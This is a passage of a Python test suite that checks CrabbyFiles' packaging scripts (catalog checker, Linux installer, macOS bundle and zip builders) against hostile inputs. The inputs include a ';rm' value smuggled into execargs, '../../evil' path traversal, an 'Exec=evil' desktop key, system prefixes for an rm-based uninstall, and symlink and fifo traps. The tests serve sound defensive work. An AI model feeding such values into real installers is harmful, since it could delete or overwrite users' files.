        dest.mkdir(parents=True, exist_ok=True)
        shutil.copy(manifest, dest / "Cargo.toml")
        if (manifest.parent / "src/main.rs").is_file():
            (dest / "src").mkdir(exist_ok=True)
            (dest / "src/main.rs").write_text("fn main() {}\n")
        for extra in manifest.parent.glob("src/bin/*.rs"):
            (dest / "src/bin").mkdir(parents=True, exist_ok=True)
            shutil.copy(extra, dest / "src/bin" / extra.name)

    def checker_on_fixture():
        return run([sys.executable,
                    str(ROOT / "packaging/check-suite-catalog.py"),
                    "--root", str(fixture)])

    check(checker_on_fixture().returncode == 0,
          "checker passes on unmutated fixture")
    tsv = fixture / "packaging/suite-apps.tsv"
    original = tsv.read_text()
    tsv.write_text("\n".join(
        line for line in original.splitlines()
        if not line.startswith("widgets\t")) + "\n")
    proc = checker_on_fixture()
    check(proc.returncode == 1 and "crabby-widgets" in proc.stdout,
          "checker fails when a catalog row is removed (drift guard)")
    tsv.write_text(original)
    iss = fixture / "packaging/windows/crabbyfiles.iss"
    iss.write_text(iss.read_text() +
                   '\nSource: "x\\crabby-nonexistent.exe"\n')
    proc = checker_on_fixture()
    check(proc.returncode == 1 and "crabby-nonexistent" in proc.stdout,
          "checker fails on a stale exe in crabbyfiles.iss")
    iss.write_text(iss.read_text().replace(
        '\nSource: "x\\crabby-nonexistent.exe"\n', ""))
    pdf_desktop = (fixture / "packaging/linux/suite"
                   / "crabby-pdf.desktop")
    pdf_desktop.write_text("\n".join(
        line for line in pdf_desktop.read_text().splitlines()
        if not line.startswith("MimeType=")) + "\n")
    proc = checker_on_fixture()
    check(proc.returncode == 1 and "crabby-pdf.desktop" in proc.stdout
          and "MimeType" in proc.stdout,
          "checker fails when a static desktop drops its catalog "
          "MimeType (Open With drift guard)")
    shutil.copy(ROOT / "packaging/linux/suite/crabby-pdf.desktop",
                pdf_desktop)
    pdf_desktop.write_text(pdf_desktop.read_text()
                           + "Exec=evil %F\n")
    proc = checker_on_fixture()
    check(proc.returncode == 1 and "duplicate key Exec" in proc.stdout,
          "checker fails on duplicate .desktop Exec key")
    shutil.copy(ROOT / "packaging/linux/suite/crabby-pdf.desktop",
                pdf_desktop)
    iss_original = iss.read_text()
    iss.write_text(iss_original.replace("[Components]",
                                        "[ComponentsX]", 1))
    proc = checker_on_fixture()
    check(proc.returncode == 1 and "Traceback" not in proc.stderr,
          "checker lists missing [Components] cleanly")
    iss.write_text(iss_original)
    # Association drift: dropping one OpenWithProgids entry, or
    # seizing a default handler, must fail the catalog checker.
    iss.write_text("\n".join(
        line for line in iss_original.splitlines()
        if ".pdf\\OpenWithProgids" not in line) + "\n")
    proc = checker_on_fixture()
    check(proc.returncode == 1 and "pdf association missing" in proc.stdout,
          "checker fails when an .iss OpenWithProgids entry drops")
    iss.write_text(iss_original + '\nRoot: HKCU; Subkey: '
                   '"Software\\Classes\\.pdf"; ValueType: string; '
                   'ValueName: ""; ValueData: "CrabbyFiles.Pdf"\n')
    proc = checker_on_fixture()
    check(proc.returncode == 1
          and "default handler must not" in proc.stdout,
          "checker fails when .iss seizes a default handler")
    iss.write_text(iss_original)
    pdf_desktop.unlink()
    os.mkfifo(pdf_desktop)
    try:
        proc = subprocess.run(
            [sys.executable,
             str(ROOT / "packaging/check-suite-catalog.py"),
             "--root", str(fixture)],
            capture_output=True, text=True, timeout=10)
        check(proc.returncode == 1
              and "Traceback" not in proc.stderr,
              "checker refuses fifo .desktop without hanging")
    except subprocess.TimeoutExpired:
        check(False, "checker refuses fifo .desktop without hanging")


    # Header/slug/field strictness: renamed or second header,
    # leading-hyphen id, junk categories/keywords all passed.
    lines = original.splitlines()
    hdr = next(i for i, l in enumerate(lines)
               if l.startswith("id\t"))
    for label, text in (
            ("renamed header", "\n".join(
                lines[:hdr] + [lines[hdr].replace(
                    "display", "WRONG")] + lines[hdr + 1:]) + "\n"),
            ("second header", "\n".join(
                lines[:hdr + 1] + [lines[hdr]] +
                lines[hdr + 1:]) + "\n"),
            ("leading-hyphen id",
             original.replace("\nwidgets\t", "\n-widgets\t")),
            ("junk categories",
             original.replace("Utility;", "Foo Bar;;", 1)),
            ("control keywords",
             original.replace("\tterminal;", "\tterm\x01inal;", 1))):
        tsv.write_text(text)
        proc = checker_on_fixture()
        check(proc.returncode == 1,
              f"checker fails on catalog {label}")
    tsv.write_text(original)


def test_linux(rows, tmp):
    bins = tmp / "linux-bin"
    stub_binaries(bins, rows)
    prefix = tmp / "prefix"
    env = dict(os.environ, CRABBY_PREFIX=str(prefix))
    install = ["bash", "packaging/linux/install.sh"]

    proc = run(install + ["--list-apps"], env=env)
    listed = [l for l in proc.stdout.splitlines()[1:] if l.strip()]
    check(proc.returncode == 0 and len(listed) == len(rows),
          f"--list-apps lists {len(rows)} catalog rows")

    proc = run(install + ["--suite=all", "--context-menus",
                          f"--bin-dir={bins}", str(bins / "crabbyfiles")],
               env=env)
    check(proc.returncode == 0, f"--suite=all installs ({proc.stderr})")
    for app_id, binary, display, group, _cats, _comment, nodisplay, \
            generic, mime, _kw, execargs, _pkg, _terminal in rows:
        exe = prefix / "bin" / binary
        desktop = prefix / "share/applications" / f"{binary}.desktop"
        check(exe.is_file() and os.access(exe, os.X_OK),
              f"linux: {binary} installed executable")
        check(desktop.is_file(), f"linux: {binary}.desktop installed")
        if not desktop.is_file() or binary == "crabbyfiles":
            continue
        text = desktop.read_text()
        if binary == "crabby-shell":
            check("NoDisplay" not in text,
                  "linux: crabby-shell entry is visible on user install")
            continue
        check(f"Name={display}" in text and
              f"GenericName={generic}" in text,
              f"linux: {binary} desktop name/generic from catalog")
        check(("NoDisplay=true" in text) == (nodisplay == "true"),
              f"linux: {binary} NoDisplay={nodisplay}")
        if mime:
            check(f"MimeType={mime}" in text,
                  f"linux: {binary} MimeType from catalog")
        if execargs:
            check(f"Exec={prefix}/bin/{binary} {execargs}" in text,
                  f"linux: {binary} Exec carries {execargs}")
    manifest = prefix / "share/crabbyfiles/installed-apps.txt"
    check(manifest.is_file() and
          set(manifest.read_text().split()) == {r[0] for r in rows},
          "linux: manifest records every installed id")
    check((prefix / "share/icons/hicolor/scalable/apps/"
           "crabbyfiles.svg").is_file(), "linux: icon installed")
    icons = prefix / "share/icons/hicolor/scalable/apps"
    for binary in ("crabby-terminal", "crabby-devmgr",
                   "crabby-diskmgr", "crabby-eventviewer",
                   "crabby-wm", "crabby-shell"):
        check((icons / f"{binary}.svg").is_file(),
              f"linux: per-app icon installed for {binary}")
        check(f"Icon={binary}" in
              (prefix / "share/applications" /
               f"{binary}.desktop").read_text(),
              f"linux: {binary} desktop uses its per-app icon")
    check("Icon=crabbyfiles" in
          (prefix / "share/applications" /
           "crabby-agent-host.desktop").read_text(),
          "linux: app without suite icon falls back to shared icon")
    check((prefix / "share/nautilus/scripts/"
           "Open in CrabbyFiles").is_file(),
          "linux: context menu installed")

    # Selective uninstall touches only the selection.
    proc = run(install + ["--uninstall", "--apps=terminal,widgets"],
               env=env)
    check(proc.returncode == 0 and
          not (prefix / "bin/crabby-terminal").exists() and
          not (prefix / "bin/crabby-widgets").exists() and
          (prefix / "bin/crabbyfiles").exists() and
          (prefix / "bin/crabby-shell").exists(),
          "linux: selective uninstall removes only the selection")
    check(not (icons / "crabby-terminal.svg").exists() and
          (icons / "crabby-devmgr.svg").is_file(),
          "linux: selective uninstall removes only its icons")

    # Full uninstall removes the rest, leaves user files alone.
    keep = prefix / "share/crabbyfiles/user-settings.txt"
    keep.write_text("mine\n")
    proc = run(install + ["--uninstall"], env=env)
    leftovers = [r[1] for r in rows
                 if (prefix / "bin" / r[1]).exists() or
                 (prefix / "share/applications" /
                  f"{r[1]}.desktop").exists()]
    check(proc.returncode == 0 and not leftovers,
          f"linux: full uninstall removes all binaries/desktops {leftovers}")
    check(keep.is_file(), "linux: uninstall leaves user settings alone")
    check(not (prefix / "share/nautilus/scripts/"
               "Open in CrabbyFiles").exists(),
          "linux: full uninstall removes context menus")

    # Missing binary: preflight fails, nothing installed.
    empty = tmp / "empty-bin"
    empty.mkdir()
    prefix2 = tmp / "prefix2"
    env2 = dict(os.environ, CRABBY_PREFIX=str(prefix2))
    proc = run(install + ["--apps=terminal", f"--bin-dir={empty}",
                          str(bins / "crabbyfiles")], env=env2)
    check(proc.returncode != 0 and not (prefix2 / "bin").exists(),
          "linux: missing binary fails preflight, installs nothing")
    proc = run(install + ["--apps=no-such-app"], env=env2)
    check(proc.returncode != 0, "linux: unknown app id rejected")

    # Argument combinations that would silently ignore input.
    for bad in (["--apps="], ["--apps=terminal,"],
                ["--uninstall", str(bins / "crabbyfiles")],
                ["--list-apps", "--uninstall"],
                ["--uninstall", "--context-menus"],
                ["--uninstall", f"--bin-dir={bins}"],
                # --help alone only; repeated flags/selections
                # refuse instead of last-won/union.
                ["--help", "--uninstall"],
                ["--uninstall", "--help"],
                ["--list-apps", "--list-apps"],
                ["--uninstall", "--uninstall"],
                ["--context-menus", "--context-menus"],
                ["--suite", "--suite=all"],
                ["--suite", "--apps=terminal"],
                ["--apps=terminal", "--apps=widgets"],
                [f"--bin-dir={bins}", f"--bin-dir={bins}"],
                ["--list-apps", "--suite"],
                ["--list-apps", "--apps=terminal"]):
        proc = run(install + bad, env=env2)
        check(proc.returncode != 0,
              f"linux: rejects {' '.join(bad)}")

    # Prefix safety: uninstall rm's under CRABBY_PREFIX, so
    # system/relative prefixes are refused before anything runs.
    for bad_prefix in ("/", "/usr", "relative/prefix",
                       # System-dir children and spellings that
                       # would dodge the exact-match check.
                       "/usr/local", "/etc/crabby", "/usr/",
                       "//usr/local", "/tmp/../usr/local",
                       "/tmp/./prefix"):
        bad_env = dict(os.environ, CRABBY_PREFIX=bad_prefix)
        proc = run(install + ["--uninstall"], env=bad_env)
        check(proc.returncode != 0 and
              ("CRABBY_PREFIX" in proc.stderr or
               "refusing" in proc.stderr),
              f"linux: refuses prefix {bad_prefix!r}")

    # Symlinked prefix: spells past the system check and
    # uninstall would rm through the link into its target.
    victim = tmp / "prefix-victim"
    (victim / "bin").mkdir(parents=True)
    (victim / "bin/crabbyfiles").write_text("precious")
    link_prefix = tmp / "link-prefix"
    link_prefix.symlink_to(victim, target_is_directory=True)
    proc = run(install + ["--list-apps"],
               env=dict(os.environ, CRABBY_PREFIX=str(link_prefix)))
    check(proc.returncode == 0 and
          (victim / "bin/crabbyfiles").read_text() == "precious",
          "linux: symlinked safe prefix resolves and is allowed")
    # A link to a safe dir resolves safe and is allowed; the
    # refusal case is a link (or ancestor link) into a system
    # dir, plus symlinked components under a real prefix.
    sys_link = tmp / "sys-link"
    sys_link.symlink_to("/usr/local", target_is_directory=True)
    for bad in (str(sys_link), str(sys_link / "crabby")):
        proc = run(install + ["--uninstall"],
                   env=dict(os.environ, CRABBY_PREFIX=bad))
        check(proc.returncode != 0 and "refusing" in proc.stderr,
              f"linux: refuses symlinked system prefix {bad!r}")
    sub_prefix = tmp / "sub-link-prefix"
    (sub_prefix).mkdir()
    (sub_prefix / "bin").symlink_to(victim / "bin",
                                    target_is_directory=True)
    proc = run(install + ["--uninstall"],
               env=dict(os.environ, CRABBY_PREFIX=str(sub_prefix)))
    check(proc.returncode != 0 and "symlinked" in proc.stderr and
          (victim / "bin/crabbyfiles").read_text() == "precious",
          "linux: refuses symlinked bin component, victim intact")
    file_prefix = tmp / "file-prefix"
    file_prefix.write_text("not a dir")
    proc = run(install + ["--uninstall"],
               env=dict(os.environ, CRABBY_PREFIX=str(file_prefix)))
    check(proc.returncode != 0 and "not a directory" in proc.stderr,
          "linux: refuses non-directory prefix")

    # Destination files: a planted symlink at a generated
    # desktop entry would be written through by the redirect;
    # install must refuse before installing anything.
    dest_prefix = tmp / "dest-link-prefix"
    (dest_prefix / "share/applications").mkdir(parents=True)
    dest_victim = tmp / "dest-victim.desktop"
    dest_victim.write_text("precious\n")
    (dest_prefix / "share/applications/"
     "crabby-terminal.desktop").symlink_to(dest_victim)
    proc = run(install + ["--apps=terminal", f"--bin-dir={bins}",
                          str(bins / "crabbyfiles")],
               env=dict(os.environ, CRABBY_PREFIX=str(dest_prefix)))
    check(proc.returncode != 0 and "destination" in proc.stderr
          and dest_victim.read_text() == "precious\n"
          and not (dest_prefix / "bin/crabbyfiles").exists(),
          "linux: refuses symlinked desktop destination, "
          "victim intact, nothing installed")
    # Hardlinked generated-desktop destination: the redirect
    # would truncate the victim link outside the prefix.
    (dest_prefix / "share/applications/"
     "crabby-terminal.desktop").unlink()
    os.link(dest_victim, dest_prefix / "share/applications/"
            "crabby-terminal.desktop")
    proc = run(install + ["--apps=terminal", f"--bin-dir={bins}",
                          str(bins / "crabbyfiles")],
               env=dict(os.environ, CRABBY_PREFIX=str(dest_prefix)))
    check(proc.returncode != 0 and "hardlinked" in proc.stderr
          and dest_victim.read_text() == "precious\n"
          and not (dest_prefix / "bin/crabbyfiles").exists(),
          "linux: refuses hardlinked desktop destination, "
          "victim intact, nothing installed")
    (dest_prefix / "share/applications/"
     "crabby-terminal.desktop").unlink()
    (dest_prefix / "bin").mkdir()
    (dest_prefix / "bin/crabby-terminal").mkdir()
    proc = run(install + ["--apps=terminal", f"--bin-dir={bins}",
                          str(bins / "crabbyfiles")],
               env=dict(os.environ, CRABBY_PREFIX=str(dest_prefix)))
    check(proc.returncode != 0 and "destination" in proc.stderr
          and not (dest_prefix / "bin/crabbyfiles").exists(),
          "linux: refuses non-regular binary destination, "
          "nothing installed")

    # Prefix with spaces and &: Exec lines must quote the path
    # (and sed must not splice the match back in via &).
    space_prefix = tmp / "my files & co"
    space_env = dict(os.environ, CRABBY_PREFIX=str(space_prefix))
    proc = run(install + ["--apps=terminal", "--context-menus",
                          f"--bin-dir={bins}",
                          str(bins / "crabbyfiles")], env=space_env)
    check(proc.returncode == 0,
          f"linux: installs into spaced prefix ({proc.stderr})")
    core_desktop = (space_prefix / "share/applications/"
                    "crabbyfiles.desktop").read_text()
    check(f'Exec="{space_prefix}/bin/crabbyfiles" %F' in core_desktop,
          "linux: core Exec quotes spaced prefix")
    term_desktop = (space_prefix / "share/applications/"
                    "crabby-terminal.desktop").read_text()
    check(f'Exec="{space_prefix}/bin/crabby-terminal"' in term_desktop,
          "linux: suite Exec quotes spaced prefix")
    servicemenu = (space_prefix / "share/kio/servicemenus/"
                   "crabbyfiles.desktop").read_text()
    check(f'Exec="{space_prefix}/bin/crabbyfiles" --select %f'
          in servicemenu,
          "linux: context-menu Exec points at installed binary")
    nemo = (space_prefix / "share/nemo/actions/"
            "crabbyfiles.nemo_action").read_text()
    check(f'Exec="{space_prefix}/bin/crabbyfiles" --select %F' in nemo,
          "linux: nemo Exec points at installed binary")
    nautilus = (space_prefix / "share/nautilus/scripts/"
                "Open in CrabbyFiles").read_text()
    check(f"exec '{space_prefix}/bin/crabbyfiles'" in nautilus,
          "linux: nautilus script points at installed binary")

    # Manifest is a union across installs and pruned by
    # selective uninstall (terminal already installed above).
    proc = run(install + ["--apps=widgets", f"--bin-dir={bins}",
                          str(bins / "crabbyfiles")], env=space_env)
    space_manifest = (space_prefix /
                      "share/crabbyfiles/installed-apps.txt")
    check(proc.returncode == 0 and
          set(space_manifest.read_text().split()) ==
          {"files", "terminal", "widgets"},
          "linux: manifest unions across selective installs")
    proc = run(install + ["--uninstall", "--apps=terminal"],
               env=space_env)
    check(proc.returncode == 0 and
          set(space_manifest.read_text().split()) ==
          {"files", "widgets"},
          "linux: selective uninstall prunes the manifest")

    # Bounded input reads: a fifo catalog must not hang the
    # installer (even --help, which must not touch the tree),
    # and a fifo/oversized manifest must refuse before anything
    # is installed or removed.
    cat_fix = tmp / "catalog-fixture"
    (cat_fix / "packaging/linux").mkdir(parents=True)
    shutil.copy(ROOT / "packaging/linux/install.sh",
                cat_fix / "packaging/linux/install.sh")
    os.mkfifo(cat_fix / "packaging/suite-apps.tsv")
    cat_install = ["bash",
                   str(cat_fix / "packaging/linux/install.sh")]
    try:
        proc = run(cat_install + ["--help"], env=env2, timeout=10)
        check(proc.returncode == 0,
              "linux: --help works with a fifo catalog")
        proc = run(cat_install + ["--list-apps"], env=env2,
                   timeout=10)
        check(proc.returncode != 0 and "catalog" in proc.stderr,
              "linux: fifo catalog refused without hanging")
    except subprocess.TimeoutExpired:
        check(False, "linux: fifo catalog refused without hanging")
    (cat_fix / "packaging/suite-apps.tsv").unlink()
    (cat_fix / "packaging/suite-apps.tsv").write_bytes(
        b"x" * (262144 + 1))
    proc = run(cat_install + ["--list-apps"], env=env2, timeout=10)
    check(proc.returncode != 0 and "catalog" in proc.stderr,
          "linux: oversized catalog refused whole")
    # Hostile catalog rows: id/binary become prefix path
    # components on install and uninstall rm, so traversal,
    # duplicates and unknown groups refuse at load.
    header = ("id\tbinary\tdisplay\tgroup\tcategories\tcomment\t"
              "nodisplay\tgeneric\tmimetype\tkeywords\texecargs\t"
              "package\tterminal\n")
    row = ("{id}\t{binary}\tX\t{group}\tUtility;\tc\tfalse\tG\t\t"
           "k;\t\tpkg\tfalse\n")
    for label, text in (
            ("traversal binary",
             header + row.format(id="evil", binary="../../evil",
                                 group="apps")),
            ("traversal id",
             header + row.format(id="../evil", binary="crabby-evil",
                                 group="apps")),
            ("duplicate id",
             header + row.format(id="dup", binary="crabby-a",
                                 group="apps")
             + row.format(id="dup", binary="crabby-b", group="apps")),
            ("unknown group",
             header + row.format(id="odd", binary="crabby-odd",
                                 group="root")),
            ("renamed header",
             header.replace("display", "WRONG")
             + row.format(id="ok", binary="crabby-ok", group="apps")),
            ("bad execargs",
             header + row.format(id="ok", binary="crabby-ok",
                                 group="apps").replace(
                                     "\tk;\t\tpkg", "\tk;\t;rm\tpkg")),
            ("no core row",
             header + row.format(id="ok", binary="crabby-ok",
                                 group="apps"))):
        (cat_fix / "packaging/suite-apps.tsv").write_text(text)
        proc = run(cat_install + ["--list-apps"], env=env2, timeout=10)
        check(proc.returncode != 0 and "catalog" in proc.stderr,
              f"linux: hostile catalog ({label}) refused")

    for label, plant in (("fifo", None), ("oversized", b"x" * 65537)):
        man_prefix = tmp / f"manifest-{label}-prefix"
        man_dir = man_prefix / "share/crabbyfiles"
        man_dir.mkdir(parents=True)
        if plant is None:
            os.mkfifo(man_dir / "installed-apps.txt")
        else:
            (man_dir / "installed-apps.txt").write_bytes(plant)
        try:
            proc = run(install + [f"--bin-dir={bins}",
                                  str(bins / "crabbyfiles")],
                       env=dict(os.environ,
                                CRABBY_PREFIX=str(man_prefix)),
                       timeout=10)
            check(proc.returncode != 0
                  and not (man_prefix / "bin/crabbyfiles").exists(),
                  f"linux: {label} manifest refused, "
                  "nothing installed")
        except subprocess.TimeoutExpired:
            check(False, f"linux: {label} manifest refused, "
                         "nothing installed")
    # Selective uninstall with an oversized manifest refuses
    # before removing the selection (terminal+widgets remain
    # installed in the spaced prefix above).
    space_manifest.write_bytes(b"x" * 65537)
    proc = run(install + ["--uninstall", "--apps=widgets"],
               env=space_env, timeout=10)
    check(proc.returncode != 0
          and (space_prefix / "bin/crabby-widgets").exists(),
          "linux: oversized manifest refuses selective "
          "uninstall before removal")
    # Unknown ids in a hand-edited manifest are dropped on
    # prune, not carried forever as phantom installs.
    space_manifest.write_text("files\nwidgets\nnot-a-real-app\n")
    proc = run(install + ["--uninstall", "--apps=widgets"],
               env=space_env, timeout=10)
    check(proc.returncode == 0
          and set(space_manifest.read_text().split()) == {"files"},
          "linux: selective uninstall drops unknown manifest ids")


def test_macos(rows, tmp):
    bins = tmp / "mac-bin"
    stub_binaries(bins, rows)
    out = tmp / "apps"
    proc = run(["sh", "packaging/macos/make-app.sh", "--suite=all",
                f"--bin-dir={bins}", f"--out={out}",
                str(bins / "crabbyfiles")])
    check(proc.returncode == 0, f"macos: --suite=all builds ({proc.stderr})")
    for app_id, binary, display, *_rest in rows:
        bundle = out / f"{display}.app"
        exe = bundle / "Contents/MacOS" / binary
        plist = bundle / "Contents/Info.plist"
        check(exe.is_file() and os.access(exe, os.X_OK),
              f"macos: {display}.app binary installed executable")
        if plist.is_file() and binary != "crabbyfiles":
            text = plist.read_text()
            check(binary in text and display in text,
                  f"macos: {display} Info.plist names binary/display")

    # Handler types generated from the catalog: document types
    # (Alternate role) + URL schemes + category per row; rows
    # claiming no MIME type get neither key. Parsed as real
    # plists, not substring-matched.
    import plistlib
    def bundle_plist(display):
        return plistlib.loads(
            (out / f"{display}.app/Contents/Info.plist").read_bytes())
    pdf = bundle_plist("Crabby PDF")
    check([d["LSItemContentTypes"] for d in
           pdf.get("CFBundleDocumentTypes", [])] == [["com.adobe.pdf"]]
          and all(d["CFBundleTypeRole"] == "Alternate"
                  for d in pdf["CFBundleDocumentTypes"])
          and pdf["LSApplicationCategoryType"]
          == "public.app-category.productivity",
          "macos: PDF bundle declares Alternate pdf document type")
    mail = bundle_plist("Crabby Mail")
    check([u["CFBundleURLSchemes"] for u in
           mail.get("CFBundleURLTypes", [])] == [["mailto"]]
          and "CFBundleDocumentTypes" not in mail,
          "macos: Mail bundle declares mailto URL scheme only")
    browser = bundle_plist("Crabby Browser")
    check([u["CFBundleURLSchemes"] for u in
           browser.get("CFBundleURLTypes", [])] == [["http", "https"]]
          and [d["LSItemContentTypes"] for d in
               browser.get("CFBundleDocumentTypes", [])]
          == [["public.html"]],
          "macos: Browser bundle declares html + http/https")
    calc = bundle_plist("Crabby Calculator")
    check("CFBundleDocumentTypes" not in calc
          and "CFBundleURLTypes" not in calc
          and calc["NSPrincipalClass"] == "NSApplication",
          "macos: no-MIME row gets no handler keys, plist intact")
    archive = bundle_plist("Crabby Archive")
    check(len(archive.get("CFBundleDocumentTypes", [])) == 8,
          "macos: Archive bundle declares all 8 catalog types")

    # Missing binary: preflight fails, no bundles written.
    (bins / "crabby-login").unlink()
    out2 = tmp / "apps2"
    proc = run(["sh", "packaging/macos/make-app.sh", "--suite=shell",
                f"--bin-dir={bins}", f"--out={out2}",
                str(bins / "crabbyfiles")])
    check(proc.returncode != 0 and not list(out2.glob("*.app")),
          "macos: missing shell binary fails preflight, no bundles")

    # Strict args: repeated/empty/conflicting flags refuse rc2
    # before any bundle work, never silently last-win.
    for args, label in (
            (["--suite=all", "--suite=apps"], "repeated --suite"),
            (["--apps=terminal", "--apps=paint"], "repeated --apps"),
            (["--apps="], "empty --apps"),
            (["--bin-dir="], "empty --bin-dir"),
            (["--out=/tmp/a", "--out=/tmp/b"], "repeated --out"),
            ([str(bins / "crabbyfiles"), "/tmp/a", "--out=/tmp/b"],
             "positional out conflicts with --out"),
            (["--suite=all", "--help"], "--help with other args"),
            (["--bogus"], "unknown option")):
        proc = run(["sh", "packaging/macos/make-app.sh", *args])
        check(proc.returncode == 2,
              f"macos: {label} refused rc2")

    # Output-dir guard: the bundle rm -rf must never land
    # through a symlink or in a system dir. A symlinked --out
    # previously deleted the existing CrabbyFiles.app inside
    # the link target (rc0); //etc/... was accepted outright.
    victim = tmp / "mac-victim"
    (victim / "CrabbyFiles.app").mkdir(parents=True)
    (victim / "CrabbyFiles.app/keep.txt").write_text("keep\n")
    out_link = tmp / "mac-out-link"
    out_link.symlink_to(victim, target_is_directory=True)
    out_file = tmp / "mac-out-file"
    out_file.write_text("not a dir\n")
    for out_arg, label in (
            (str(out_link), "symlinked --out"),
            ("//etc/crabby-probe-out", "doubled-slash system --out"),
            ("/usr/local/crabby-probe-out", "system --out"),
            (f"{tmp}/../mac-apps", "dot-component --out"),
            (str(out_file), "existing-file --out")):
        proc = run(["sh", "packaging/macos/make-app.sh",
                    str(bins / "crabbyfiles"), f"--out={out_arg}"])
        check(proc.returncode == 2,
              f"macos: {label} refused rc2 ({proc.stderr})")
    check((victim / "CrabbyFiles.app/keep.txt").read_text() == "keep\n",
          "macos: symlinked --out victim bundle intact")

    # Bounded reads: a fifo catalog/Cargo.toml/icon in the tree
    # must refuse, never hang the packager; an oversize catalog
    # refuses whole; --help never touches the tree.
    fix = tmp / "mac-bound-fixture"
    (fix / "packaging/macos").mkdir(parents=True)
    for name in ("make-app.sh", "Info.plist", "Info-suite.plist.in"):
        shutil.copy(ROOT / "packaging/macos" / name,
                    fix / "packaging/macos" / name)
    shutil.copy(ROOT / "packaging/suite-apps.tsv",
                fix / "packaging/suite-apps.tsv")
    (fix / "crates/app").mkdir(parents=True)
    shutil.copy(ROOT / "crates/app/Cargo.toml",
                fix / "crates/app/Cargo.toml")
    shutil.copy(ROOT / "LICENSE", fix / "LICENSE")
    shutil.copytree(ROOT / "assets/icons", fix / "assets/icons")
    (fix / "brand/logo").mkdir(parents=True)
    shutil.copy(ROOT / "brand/logo/crabbyfiles-icon-1024.png",
                fix / "brand/logo/crabbyfiles-icon-1024.png")
    stub = fix / "crabbyfiles"
    stub.write_text("#!/bin/sh\nexit 0\n")
    stub.chmod(0o755)
    script = str(fix / "packaging/macos/make-app.sh")

    def run_bound(args):
        try:
            return subprocess.run(
                ["sh", script, *args], text=True,
                capture_output=True, timeout=15,
                env=dict(os.environ,
                         CRABBY_ALLOW_STUB_BINARIES="1"))
        except subprocess.TimeoutExpired:
            return None

    catalog_path = fix / "packaging/suite-apps.tsv"
    catalog_bytes = catalog_path.read_bytes()
    catalog_path.unlink()
    os.mkfifo(catalog_path)
    proc = run_bound([str(stub), f"--out={tmp}/mac-bound-out"])
    check(proc is not None and proc.returncode == 1
          and "not a regular file" in proc.stderr,
          "macos: fifo catalog refused, no hang")
    catalog_path.unlink()
    catalog_path.write_bytes(catalog_bytes + b"#" * 262144)
    proc = run_bound([str(stub), f"--out={tmp}/mac-bound-out"])
    check(proc is not None and proc.returncode == 1
          and "exceeds 262144 bytes" in proc.stderr,
          "macos: oversize catalog refused whole")
    catalog_path.write_bytes(catalog_bytes)
    cargo_path = fix / "crates/app/Cargo.toml"
    cargo_bytes = cargo_path.read_bytes()
    cargo_path.unlink()
    os.mkfifo(cargo_path)
    proc = run_bound(["--help"])
    check(proc is not None and proc.returncode == 0,
          "macos: --help works with fifo Cargo.toml")
    proc = run_bound([str(stub), f"--out={tmp}/mac-bound-out"])
    check(proc is not None and proc.returncode == 1
          and "not a regular file" in proc.stderr,
          "macos: fifo Cargo.toml refused, no hang")
    cargo_path.unlink()
    cargo_path.write_bytes(cargo_bytes)
    icon_path = fix / "assets/icons/crabbyfiles-512.png"
    icon_bytes = icon_path.read_bytes()
    icon_path.unlink()
    os.mkfifo(icon_path)
    proc = run_bound([str(stub), f"--out={tmp}/mac-bound-out"])
    check(proc is not None and proc.returncode != 0
          and "not a regular file" in proc.stderr,
          "macos: fifo icon refused, no hang")
    icon_path.unlink()
    icon_path.write_bytes(icon_bytes)
    proc = run_bound([str(stub), f"--out={tmp}/mac-bound-out"])
    check(proc is not None and proc.returncode == 0
          and (tmp / "mac-bound-out/CrabbyFiles.app/Contents/Resources"
               / "crabbyfiles.icns").is_file(),
          "macos: plain fixture tree builds with icns")



def test_portable_zips(rows, tmp):
    """package-zip scripts stage exactly what the release ships."""
    import hashlib
    import zipfile
    fix = tmp / "zip-fixture"
    (fix / "packaging").mkdir(parents=True)
    shutil.copytree(ROOT / "packaging/macos", fix / "packaging/macos")
    shutil.copytree(ROOT / "packaging/windows", fix / "packaging/windows",
                    ignore=shutil.ignore_patterns("msix", "store-listing",
                                                  "winget"))
    (fix / "packaging/linux").mkdir(parents=True)
    shutil.copy(ROOT / "packaging/linux/package-zip.sh",
                fix / "packaging/linux/package-zip.sh")
    shutil.copy(ROOT / "packaging/suite-apps.tsv",
                fix / "packaging/suite-apps.tsv")
    (fix / "crates/app").mkdir(parents=True)
    shutil.copy(ROOT / "crates/app/Cargo.toml",
                fix / "crates/app/Cargo.toml")
    (fix / "docs").mkdir()
    for name in ("LICENSE", "README.md"):
        shutil.copy(ROOT / name, fix / name)
    for name in ("USER_GUIDE.md", "SHELL_INTEGRATION.md"):
        shutil.copy(ROOT / "docs" / name, fix / "docs" / name)
    shutil.copytree(ROOT / "assets/icons", fix / "assets/icons")
    shutil.copytree(ROOT / "brand", fix / "brand")
    bins = tmp / "zip-bin"
    stub_binaries(bins, rows)
    mac = str(fix / "packaging/macos/package-zip.sh")

    def zip_entries(path):
        with zipfile.ZipFile(path) as zf:
            return {i.filename: i for i in zf.infolist()}

    def sha_line_ok(proc, path):
        digest = hashlib.sha256(path.read_bytes()).hexdigest()
        return f"{digest}  {path.name}" in proc.stdout

    # Stub binaries refuse by default (arch/magic gating); the
    # fixture runs below opt in via CRABBY_ALLOW_STUB_BINARIES=1
    # in run(). Without it, no zip may be written.
    no_stub = {"CRABBY_ALLOW_STUB_BINARIES": "0"}
    proc = run(["sh", mac, str(bins / "crabbyfiles"), "arm64"],
               env=no_stub)
    check(proc.returncode != 0
          and not (fix / "dist/crabbyfiles-macos-arm64.zip").exists(),
          "macos zip: stub binary refused without allow-stub")
    proc = run(["sh", str(fix / "packaging/linux/package-zip.sh"),
                str(bins / "crabbyfiles"), "x86_64"], env=no_stub)
    check(proc.returncode != 0
          and not (fix / "dist/crabbyfiles-linux-x86_64.zip").exists(),
          "linux zip: stub binary refused without allow-stub")

    # macOS core zip: app bundle + install notes + license, the
    # staged binary keeps its exec bit inside the zip, the
    # printed SHA line matches the file, stage dir is cleaned.
    proc = run(["sh", mac, str(bins / "crabbyfiles"), "arm64"])
    zpath = fix / "dist/crabbyfiles-macos-arm64.zip"
    check(proc.returncode == 0 and zpath.is_file(),
          f"macos zip: core zip written ({proc.stderr})")
    if zpath.is_file():
        entries = zip_entries(zpath)
        exe = entries.get("CrabbyFiles.app/Contents/MacOS/crabbyfiles")
        check(exe is not None
              and (exe.external_attr >> 16) & 0o111,
              "macos zip: CrabbyFiles.app binary staged executable")
        check("INSTALL-MACOS.md" in entries and "LICENSE" in entries,
              "macos zip: INSTALL-MACOS.md + LICENSE staged")
        check(sha_line_ok(proc, zpath),
